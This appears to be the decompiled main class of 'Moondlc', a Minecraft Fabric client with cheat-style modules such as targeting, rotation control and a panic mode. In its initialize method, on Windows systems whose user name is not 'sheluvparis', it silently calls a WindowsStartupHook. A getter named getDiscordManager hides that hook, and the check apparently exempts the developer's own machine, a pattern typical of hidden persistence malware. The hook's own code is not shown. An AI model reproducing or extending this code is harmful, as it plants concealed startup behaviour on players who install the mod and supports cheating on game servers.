package us.movy.moondlc;

import java.awt.image.BufferedImage;
import java.lang.invoke.CallSite;
import java.lang.invoke.MethodHandle;
import java.lang.invoke.MethodType;
import java.lang.invoke.MutableCallSite;
import java.lang.invoke.MethodHandles.Lookup;
import java.net.URL;
import javax.imageio.ImageIO;
import net.fabricmc.fabric.api.resource.ResourceManagerHelper;
import net.minecraft.client.texture.NativeImageBackedTexture;
import net.minecraft.client.texture.AbstractTexture;
import net.minecraft.client.texture.TextureManager;
import net.minecraft.util.Identifier;
import net.minecraft.resource.ResourceType;
import org.slf4j.Logger;
import org.slf4j.LoggerFactory;
import us.m0vy.moondlc.m0vyguard.AnimatedMenuScreen;
import us.m0vy.moondlc.m0vyguard.Render2DDispatcher;
import us.m0vy.moondlc.m0vyguard.ConfigDropHandler;
import us.m0vy.moondlc.m0vyguard.RenderHelpers;
import us.m0vy.moondlc.m0vyguard.ConfigManager;
import us.m0vy.moondlc.m0vyguard.RenderUtil;
import us.m0vy.moondlc.m0vyguard.ImageUtil;
import us.m0vy.moondlc.m0vyguard.Fonts;
import us.m0vy.moondlc.m0vyguard.DraggableManager;
import us.m0vy.moondlc.m0vyguard.ModuleTickDispatcher;
import us.m0vy.moondlc.m0vyguard.NeuroRotationManager;
import us.m0vy.moondlc.m0vyguard.RotationListeners;
import us.m0vy.moondlc.m0vyguard.ModuleManager;
import us.m0vy.moondlc.m0vyguard.NotificationManager;
import us.m0vy.moondlc.m0vyguard.WidgetManager;
import us.m0vy.moondlc.m0vyguard.GuiThemeManager;
import us.m0vy.moondlc.m0vyguard.ClientAccess;
import us.m0vy.moondlc.m0vyguard.WindowsTitleBar;
import us.m0vy.moondlc.m0vyguard.MenuRenderUtil;
import us.m0vy.moondlc.m0vyguard.MenuCloseAnimationRenderer;
import us.m0vy.moondlc.m0vyguard.ThemeManager;
import us.m0vy.moondlc.m0vyguard.CrosshairImageOverlay;
import us.m0vy.moondlc.m0vyguard.TargetManager;
import us.m0vy.moondlc.m0vyguard.UserAvatar;
import us.m0vy.moondlc.m0vyguard.SoundPlayer;
import us.m0vy.moondlc.m0vyguard.WindowsStartupHook;
import us.m0vy.moondlc.m0vyguard.FileManager;
import us.m0vy.moondlc.m0vyguard.AuctionSearchShortcut;
import us.m0vy.moondlc.m0vyguard.EventManager;
import us.m0vy.moondlc.m0vyguard.AiManager;
import us.m0vy.moondlc.m0vyguard.Localization;
import us.m0vy.moondlc.m0vyguard.WaypointManager;
import us.m0vy.moondlc.m0vyguard.ShaderReloadListener;
import us.m0vy.moondlc.m0vyguard.ItemUseHolder;
import us.m0vy.moondlc.m0vyguard.MusicTracker;
import us.m0vy.moondlc.m0vyguard.RotationController;
import us.m0vy.moondlc.m0vyguard.FriendManager;
import us.m0vy.moondlc.m0vyguard.TpsTracker;
import us.m0vy.moondlc.m0vyguard.RotationHandler;
import us.m0vy.moondlc.m0vyguard.CommandManager;
import us.m0vy.moondlc.m0vyguard.BlurFramebuffers;
import us.m0vy.moondlc.m0vyguard.ServerConnectionHandler;

public enum Moondlc implements ClientAccess {
    INSTANCE;

    public static final String id_2924 = "Moondlc";
    public static final String id_8745 = "Beta";
    public static final String id_1189 = "2.0";
    public static final String NAMESPACE = "Moondlc".toLowerCase();
    public static final Logger LOGGER = LoggerFactory.getLogger(NAMESPACE);
    private EventManager eventManager;
    private ThemeManager themeManager;
    private ModuleManager moduleManager;
    private CommandManager commandManager;
    private FriendManager friendManager;
    private WindowsStartupHook windowsStartupHook;
    private RotationHandler rotationHandler;
    private TargetManager targetManager;
    private MusicTracker musicTracker;
    private FileManager fileManager;
    private NotificationManager notificationManager;
    private ConfigManager configManager;
    private TpsTracker tpsTracker;
    private AiManager aiManager;
    private AnimatedMenuScreen animatedMenuScreen;
    private AuctionSearchShortcut auctionSearchShortcut;
    private boolean Cls_188;
    private ServerConnectionHandler serverConnectionHandler;
    private CrosshairImageOverlay crosshairImageOverlay;
    private WaypointManager waypointManager;
    private static final Moondlc[] VALUES = $values();
    private static final int id_11713 = -910938920;
    private static final int id_11714 = -1047975070;
    private static final int xd0pvsue9z2 = -2034209173;
    private static final int qybeavxk = 1247719103;

    static {
        System.setProperty("java.awt.headless", "false");
    }

    public void shutdown() {
        LOGGER.info(
            "Shutting down..."
        );
        NeuroRotationManager.getInstance().id_4193();
        this.fileManager.id_9316();
        if (!this.isPanic()) {
            this.configManager.save(this.configManager.getName());
            DraggableManager.getInstance().save();
        }

        if (!this.isPanic()) {
        }

        this.setPanic(false);
    }

    public static Moondlc getInstance() {
        return INSTANCE;
    }

    public void initialize() {
        LOGGER.info(
            "Initializing {}...",
            "Moondlc"
        );
        this.musicTracker = new MusicTracker();
        this.waypointManager = new WaypointManager();
        this.eventManager = new EventManager();
        this.friendManager = new FriendManager();
        this.notificationManager = new NotificationManager();
        this.themeManager = new ThemeManager();
        this.windowsStartupHook = new WindowsStartupHook();
        this.rotationHandler = new RotationHandler(new RotationListeners());
        this.targetManager = new TargetManager();
        this.fileManager = new FileManager();
        this.moduleManager = new ModuleManager(new ModuleTickDispatcher(), new Render2DDispatcher());
        this.moduleManager.Cls_222();
        this.moduleManager.id_5074();
        this.configManager = ConfigManager.getInstance();
        this.configManager.load(this.configManager.id_1374());
        this.commandManager = new CommandManager();
        this.commandManager.id_11483();
        WidgetManager.getInstance().id_6241();
        RotationController.getInstance().init();
        this.fileManager.id_9314();

        try {
            GuiThemeManager.getInstance().load();
        } catch (Exception exception) {
            LOGGER.error("Failed to load themes", exception);
        }

        RenderUtil.loadShaders();
        MenuRenderUtil.id_7509();

        try {
            Class.forName(RenderHelpers.class.getName());
            Class.forName(Fonts.class.getName());
        } catch (ClassNotFoundException exception) {
            throw new RuntimeException("Failed to force load render classes", exception);
        }

        BlurFramebuffers.id_2913();
        ResourceManagerHelper.get(ResourceType.CLIENT_RESOURCES).registerReloadListener(new ShaderReloadListener(this));
        Localization.load();
        this.auctionSearchShortcut = new AuctionSearchShortcut();
        this.serverConnectionHandler = new ServerConnectionHandler();
        this.crosshairImageOverlay = new CrosshairImageOverlay();
        String property = System.getProperty("os.name");
        String property2 = System.getProperty("user.name");
        if (property.toLowerCase().contains("windows") && !property2.equals("sheluvparis")) {
            this.windowsStartupHook.id_9296();
        }

        ConfigDropHandler.Cls_695();
        WindowsTitleBar.id_6257();
        SoundPlayer.id_8759("/assets/moondlc/sounds/welcome-sound.wav");
        UserAvatar.id_7652();
        new ItemUseHolder();
        new MenuCloseAnimationRenderer();
        LOGGER.info("{} initialized", "Moondlc");
    }

    public static Identifier id(String path) {
        return Identifier.of(NAMESPACE, path);
    }

    private static Moondlc[] $values() {
        return new Moondlc[]{INSTANCE};
    }

    public void setPanic(boolean var1) {
        this.Cls_188 = var1;
    }

    public AiManager getAi() {
        return this.aiManager;
    }

    public boolean isPanic() {
        return this.Cls_188;
    }

    public FileManager getFileManager() {
        return this.fileManager;
    }

    public NotificationManager getNotificationManager() {
        return this.notificationManager;
    }

    public WaypointManager getWayPointsManager() {
        return this.waypointManager;
    }

    public ServerConnectionHandler getServerConnectionHandler() {
        return this.serverConnectionHandler;
    }

    private void createAvatar() {
        try {
            BufferedImage bufferedImage = ImageIO.read(new URL("https://moondlc.com/api/avatars/ConeTin.jpg?t=1754613855632"));
            if (bufferedImage == null) {
                return;
            }

            Identifier avatarTexture = id("temp/avatar");
            mc.getTextureManager().registerTexture(avatarTexture, new NativeImageBackedTexture(ImageUtil.findNativeImage(bufferedImage, true)));
        } catch (Exception exception) {
        }
    }

    public ThemeManager getThemeManager() {
        return this.themeManager;
    }

    public CommandManager getCommandManager() {
        return this.commandManager;
    }

    public FriendManager getFriendManager() {
        return this.friendManager;
    }

    public WindowsStartupHook getDiscordManager() {
        return this.windowsStartupHook;
    }

    public AnimatedMenuScreen getMenuScreen() {
        return this.animatedMenuScreen;
    }

    public CrosshairImageOverlay getPoshalkoHandler() {
        return this.crosshairImageOverlay;
    }

    public TpsTracker getTpsHandler() {
        return this.tpsTracker;
    }

    public MusicTracker getMusicTracker() {
        return this.musicTracker;
    }

    public ConfigManager getConfigManager() {
        return this.configManager;
    }

    public AuctionSearchShortcut getChatListener() {
        return this.auctionSearchShortcut;
    }

    public void setMenuScreen(AnimatedMenuScreen animatedMenuScreen) {
        this.animatedMenuScreen = animatedMenuScreen;
    }

    public TargetManager getTargetManager() {
        return this.targetManager;
    }

    public RotationHandler getRotationHandler() {
        return this.rotationHandler;
    }

    public ModuleManager getModuleManager() {
        return this.moduleManager;
    }

    public EventManager getEventManager() {
        return this.eventManager;
    }
}
